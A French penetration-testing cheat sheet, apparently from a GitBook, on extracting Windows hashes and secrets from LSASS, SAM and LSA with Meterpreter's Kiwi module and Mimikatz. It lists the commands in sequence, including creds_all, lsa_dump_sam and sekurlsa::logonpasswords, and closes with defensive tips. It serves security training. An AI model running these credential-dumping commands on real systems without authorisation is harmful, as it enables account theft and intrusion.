---
description: >-
  Extraire des hashes et secrets Windows avec Mimikatz ou Kiwi dans un lab
  autorisé.
icon: key
---

# Extraction de hashes avec Mimikatz

{% hint style="info" %}
Mimikatz et Kiwi permettent d'extraire des secrets Windows depuis LSASS, la base SAM ou les secrets LSA. Ces informations peuvent ensuite servir à valider l'impact d'un accès local ou d'une compromission de session.
{% endhint %}

## Module Kiwi dans Meterpreter

```
load kiwi
```

<figure><img src="../../.gitbook/assets/image (2923).png" alt=""><figcaption></figcaption></figure>

Lister les identifiants accessibles:

```
creds_all
```

<figure><img src="../../.gitbook/assets/image (2924).png" alt=""><figcaption></figcaption></figure>

## Dump SAM et secrets LSA

```
lsa_dump_sam
```

<figure><img src="../../.gitbook/assets/image (2925).png" alt=""><figcaption></figcaption></figure>

```
lsa_dump_secrets
```

<figure><img src="../../.gitbook/assets/image (2926).png" alt=""><figcaption></figcaption></figure>

## Exécution de Mimikatz

```
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe
lsadump::sam
lsadump::secrets
sekurlsa::logonpasswords
```

<figure><img src="../../.gitbook/assets/image (2927).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2928).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2930).png" alt=""><figcaption></figcaption></figure>

## À retenir

* LSASS peut contenir des identifiants de sessions actives.
* La SAM contient les hashes NTLM des comptes locaux.
* En défense, activer Credential Guard, limiter les privilèges locaux et surveiller l'accès à LSASS.
